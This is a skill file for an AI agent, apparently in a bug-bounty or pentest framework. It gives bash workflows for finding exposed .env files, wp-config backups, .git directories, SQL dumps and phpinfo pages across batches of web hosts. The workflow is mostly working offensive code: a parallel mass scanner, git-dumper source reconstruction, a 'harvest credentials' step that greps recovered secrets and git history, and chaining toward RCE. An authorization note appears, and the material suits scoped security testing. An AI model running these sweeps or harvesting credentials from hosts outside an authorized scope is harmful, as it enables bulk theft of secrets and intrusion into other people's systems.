---
name: source-leak-hunt
description: 'Hunts exposed source, config, and secret files on web applications — environment
  and config leaks (.env, .env.local/.production/.backup, wp-config.php.bak, wp-config.php~,
  config.php.bak, settings.py, application.properties), version-control exposure (.git/config,
  .git/HEAD, exposed .git directory → full source reconstruction, .svn/entries, .hg, .bzr),
  database and archive dumps (backup.sql, dump.sql, db.sql.gz, .tar.gz, .zip backups), editor
  and OS artifacts (vim .swp/~, .DS_Store directory listing), debug and info leaks (debug.log,
  error_log, info.php/phpinfo.php, /actuator/env, /server-status), and API/source descriptors
  (swagger.json, openapi.json, .map sourcemaps). Includes content-based false-positive filtering
  (SPA catch-all 200s, CDN error pages, parked domains) and a parse-to-confirm verification gate.
  Use when probing a live host or a batch of domains for exposed secrets, credentials, source
  code, backups, or git directories, or harvesting creds from a confirmed leak. Activates for
  .env/.git/.svn, wp-config backups, phpinfo, debug.log, swagger, sourcemaps, and httpx/nuclei.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- source-leak
- config-exposure
- secrets
- dotenv
- git-exposure
- svn-exposure
- backup-files
- phpinfo
- sourcemaps
- recon
- bug-bounty
- ATT&CK-T1592
- ATT&CK-T1552.001
- CWE-538
- CWE-540
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1592
- T1552.001
- T1083
owasp:
- A05:2021-Security-Misconfiguration
- A01:2021-Broken-Access-Control
related_skills:
- hunt-lfi
- api-noauth-hunt
- hunt-rce
---
# Source & Config Leak Hunting

## When to Use

Use this skill when a target (or a batch of targets) is live and you want to surface files the
application never meant to serve to the public: environment files, config backups, exposed
`.git`/`.svn` directories, database dumps, editor swap files, debug logs, and source maps.
Source/config leaks are among the most common high-impact findings — a single readable `.env`
or `wp-config.php.bak` hands over DB credentials, API keys, and app secrets with no exploitation
required.

This is a recon sweep, highest value when run across many hosts:

- **Critical leaks** — `.env`, `wp-config.php.bak`, `backup.sql`, exposed `.git` (reconstruct
  full source) → credentials, secrets, source code.
- **High leaks** — `.git/config`, `debug.log`, `error_log`, `phpinfo.php`, `/actuator/env` →
  paths, queries, framework internals, environment dumps.
- **Lower-value** — `Dockerfile`, `docker-compose.yml`, `.DS_Store`, sourcemaps → architecture,
  directory structure, client-side hints that feed other skills.

**Authorization:** only scan hosts covered by an explicit, written engagement scope. This sweep
fetches files that may contain secrets and PII; confirm the domains are in scope before
scanning, throttle to avoid hammering shared hosts, and never reuse recovered credentials
outside what the engagement permits.

## Prerequisites

- `curl`, `httpx`, and (optionally) `nuclei` with the exposure templates.
- A list of live URLs — e.g. the output of `subfinder | httpx` or a prior recon phase.
- A scratch output directory for verified leaks and their saved bodies.
- For `.git` exposure: `git-dumper` (reconstructs source from an exposed `.git/`).

## Verification Gate (read first — non-negotiable)

A bare HTTP 200 is **not** a leak. Single-page apps, CDNs, and parked domains return 200 with
catch-all HTML for *any* path — without content verification, false positives exceed 70%. The
grounding discipline: claim a leak only when the body actually parses as the file it claims to be.

**NOT confirmation:**
- HTTP 200 alone — SPAs serve `index.html` for every path; CDNs (CloudFront/S3) return 200 with
  an XML/HTML error body for missing files.
- A parked/for-sale page — generic parking serves the same landing page for `/.env`,
  `/.git/config`, `/info.php` alike.
- Your requested path echoed in a 404-styled page.

**IS confirmation (the body must match the file type):**
- `.env` → contains `DB_`, `APP_`, `_KEY`, `_SECRET`, `PASSWORD`, or `TOKEN` assignments.
- `wp-config.php.bak` / `~` → contains `DB_NAME` and `DB_PASSWORD` (raw PHP, not rendered).
- `.git/config` → contains a literal `[core]` section header; `.git/HEAD` → `ref: refs/heads/…`.
- `backup.sql` → contains DDL/DML (`CREATE TABLE`, `INSERT INTO`, `DROP TABLE`).
- `phpinfo.php` → contains `PHP Version` / `phpinfo()` output tables.

**Parked-domain early-exit:** if two unrelated paths (e.g. `/robots.txt` and `/.env`) return
200 with near-identical bodies (same body hash, same `<title>`, or keywords like "for sale" /
"parked"), mark the domain parked and skip the rest of its source-leak checks.

## Workflow

### Step 1 — Quick single-target probe
```bash
TARGET="https://example.com"
for path in .env .env.local .env.production .env.backup .git/config .git/HEAD \
  wp-config.php.bak "wp-config.php~" config.php.bak backup.sql dump.sql debug.log \
  error_log info.php phpinfo.php .svn/entries .DS_Store docker-compose.yml Dockerfile \
  swagger.json openapi.json; do
  code=$(curl -sk -o /dev/null -w "%{http_code}" --max-time 5 "$TARGET/$path")
  [ "$code" = "200" ] && echo "HTTP 200: $TARGET/$path"
done
```

### Step 2 — Parallel mass scan with content verification
Save as `source-leak-scan.sh` and run `./source-leak-scan.sh live-urls.txt`:
```bash
#!/bin/bash
URLS_FILE="$1"; OUTDIR="./leaks"; mkdir -p "$OUTDIR"
PATHS=(.env .env.local .env.production .env.backup .git/config .git/HEAD \
  wp-config.php.bak "wp-config.php~" backup.sql dump.sql debug.log error_log \
  info.php phpinfo.php .svn/entries .DS_Store docker-compose.yml)
declare -A PAT
PAT[".env"]='DB_|APP_|_KEY|_SECRET|PASSWORD|TOKEN'
PAT[".env.local"]='DB_|APP_|_KEY|_SECRET'
PAT[".env.production"]='DB_|APP_|_KEY|_SECRET'
PAT[".env.backup"]='DB_|APP_|_KEY|_SECRET'
PAT["wp-config.php.bak"]='DB_NAME|DB_PASSWORD|AUTH_KEY'
PAT["wp-config.php~"]='DB_NAME|DB_PASSWORD'
PAT[".git/config"]='\[core\]'
PAT[".git/HEAD"]='ref: refs/'
PAT["backup.sql"]='CREATE TABLE|INSERT INTO|DROP TABLE'
PAT["dump.sql"]='CREATE TABLE|INSERT INTO'
PAT["debug.log"]='PHP|ERROR|WARNING|Stack trace'
PAT["error_log"]='PHP|ERROR|Stack trace'
PAT["info.php"]='PHP Version|phpinfo'
PAT["phpinfo.php"]='PHP Version|phpinfo'
PAT[".svn/entries"]='dir|svn:'
scan_target() {
  local url="$1" tmp="/tmp/leak_$$_$RANDOM.tmp"
  local domain; domain=$(echo "$url" | sed 's|https\?://||; s|/.*||')
  for path in "${PATHS[@]}"; do
    local code; code=$(curl -sk -o "$tmp" -w "%{http_code}" --max-time 5 "$url/$path" 2>/dev/null)
    [ "$code" = "200" ] || continue
    local body; body=$(head -c 2000 "$tmp"); local pat="${PAT[$path]}"
    if [ -n "$pat" ] && echo "$body" | grep -qiE "$pat"; then
      echo "[LEAK] $url/$path (VERIFIED)"
      echo "$url/$path" >> "$OUTDIR/${domain}_leaks.txt"
      cp "$tmp" "$OUTDIR/${domain}_${path//\//_}.content" 2>/dev/null
    fi
  done
  rm -f "$tmp"
}
export -f scan_target; export OUTDIR PATHS
cat "$URLS_FILE" | xargs -P 30 -I {} bash -c 'scan_target "{}"'
echo "[+] Done -> $OUTDIR/"
```

### Step 3 — Exposed `.git` → full source reconstruction
When `.git/config` or `.git/HEAD` verifies, pull the whole repository:
```bash
pip3 install git-dumper
git-dumper https://example.com/.git/ ./example-src
# then mine the recovered tree for secrets and new sinks:
grep -rinE '(api_key|secret|password|token|aws_access_key_id)\s*[=:]' ./example-src
git -C ./example-src log --oneline   # deleted secrets often live in history
```

### Step 4 — Harvest credentials from verified leaks
```bash
grep -rhE '(DB_|APP_|_KEY|_SECRET|PASSWORD|TOKEN)=' ./leaks/*.env*.content | sort -u
grep -rhE 'DB_NAME|DB_USER|DB_PASSWORD|DB_HOST|AUTH_KEY' ./leaks/*wp-config* 2>/dev/null
grep -rh 'url = ' ./leaks/*.git_config.content 2>/dev/null   # may embed user:pass@host
```

### Step 5 — Prioritize deep-dive targets
```bash
for f in ./leaks/*_leaks.txt; do
  c=$(wc -l < "$f"); [ "$c" -ge 3 ] && echo "$(basename "$f" _leaks.txt): $c leaks"
done | sort -t: -k2 -rn
```

### Step 6 — Templated sweep (cross-check)
```bash
httpx-toolkit -l live-urls.txt -path "/.env,/.git/config,/wp-config.php.bak,/backup.sql" \
  -mc 200 -ms "DB_PASSWORD,DB_NAME,[core],CREATE TABLE" -silent
nuclei -l live-urls.txt -tags exposure,config,backup -severity medium,high,critical
```

## Leak Reference

| Path | Exposes | Severity | Confirm body contains |
|------|---------|----------|-----------------------|
| `.env` / `.env.local` / `.env.production` | DB creds, API keys, app secrets | Critical | `DB_`/`_KEY`/`_SECRET`/`PASSWORD` |
| `wp-config.php.bak` / `wp-config.php~` | MySQL password, WP salts | Critical | `DB_NAME`, `DB_PASSWORD` |
| exposed `.git/` (config+HEAD) | full source via git-dumper | Critical/High | `[core]`, `ref: refs/` |
| `backup.sql` / `dump.sql` / `*.sql.gz` | full database dump | Critical | `CREATE TABLE`, `INSERT INTO` |
| `.svn/entries` / `.hg` / `.bzr` | source tree / repo metadata | High | `dir`, `svn:` |
| `debug.log` / `error_log` | paths, SQL queries, stack traces | High | `PHP`, `Stack trace` |
| `info.php` / `phpinfo.php` | PHP config, `disable_functions`, env | High | `PHP Version`, `phpinfo` |
| `/actuator/env` (Spring) | full environment + secrets | High | JSON `propertySources` |
| `*.js.map` sourcemaps | original client source, comments | Medium | `"sources":`, `"mappings":` |
| `docker-compose.yml` / `Dockerfile` | architecture, build args, ports | Low/Medium | `services:`, `FROM ` |
| `.DS_Store` | directory listing (macOS) | Low | `Bud1` magic bytes |

## Validation Gate (before reporting)

Confirm all three — the grounding gate that separates a leak from a 200:

1. **What can the attacker do now?** Show the *content* proving the file is real (a `DB_PASSWORD=`
   line, a `[core]` git config, DDL in a SQL dump) — not a bare 200. For `.git`, show a
   reconstructed file. A parked-page or SPA catch-all body is retracted.
2. **What does the victim lose?** Live DB/API/cloud credentials → backend takeover (Critical);
   source disclosure → secrets + new attack surface (High); architecture/debug info → recon
   only (Low). Name what the leaked file actually yields, and test recovered creds only within
   scope.
3. **Reproducible in 10 minutes from scratch?** The URL still returns the file, the body still
   matches the verification pattern, and a second person fetches the same content with one curl.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Source/config leak** | A sensitive file served by the web root that should never be public |
| **Content verification** | Confirming the body matches the file type, not trusting HTTP 200 |
| **SPA catch-all** | Single-page app returning `index.html` (200) for any path — top false positive |
| **Parked-domain 200** | For-sale/parking page serving identical content for every path |
| **`.git` exposure** | A readable `.git/` directory that lets `git-dumper` rebuild full source |

## Tools & Systems

- **curl** — the core probe; `-w "%{http_code}"` plus body grep for verification
- **httpx** — fast multi-path 200 + body-match sweep across many hosts (`-mc`, `-ms`)
- **nuclei** — `exposure`/`config`/`backup` templates as a cross-check
- **git-dumper** — reconstructs source from an exposed `.git/` directory
- **subfinder** — enumerate hosts to feed the live-URL list

## Common Pitfalls

- **Trusting HTTP 200.** The defining false positive — SPAs and CDNs return 200 for everything.
  Always verify the body matches the file type (see the Verification Gate).
- **Parked domains.** Every path returns the same landing page — early-exit on identical bodies
  across unrelated paths.
- **Truncated large files.** `error_log`/dumps can be multi-MB — sample with `curl -r 0-5000`
  rather than downloading the whole thing.
- **`.git/HEAD` lone positive.** Some themes ship a real `.git/HEAD` — verify `.git/config` and
  attempt a `git-dumper` pull before claiming source exposure.
- **Reporting low-value info as Critical.** A `Dockerfile` or `.DS_Store` is recon, not a
  credential leak — grade by what the file actually contains.

## Related Skills & Chains

- **hunt-lfi** — an LFI primitive reads the same targets server-side when they aren't web-exposed
  (`.env`, `wp-config.php`, `/proc/self/environ`); leaked source reveals new include sinks.
- **api-noauth-hunt** — leaked `.env`/swagger files expose API base URLs, keys, and undocumented
  endpoints that feed unauthenticated-API testing.
- **hunt-rce** — recovered DB creds, `/actuator/env` secrets, or full source frequently chain to
  RCE (deserialization keys, machineKey, admin creds).
- Pairs with Hannibal's recon dorks for `intitle:"index of"`, `ext:env`, and `ext:sql` — dorks
  surface candidate exposed files; this skill verifies and harvests them.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures; see the source repo for the full report citations.*
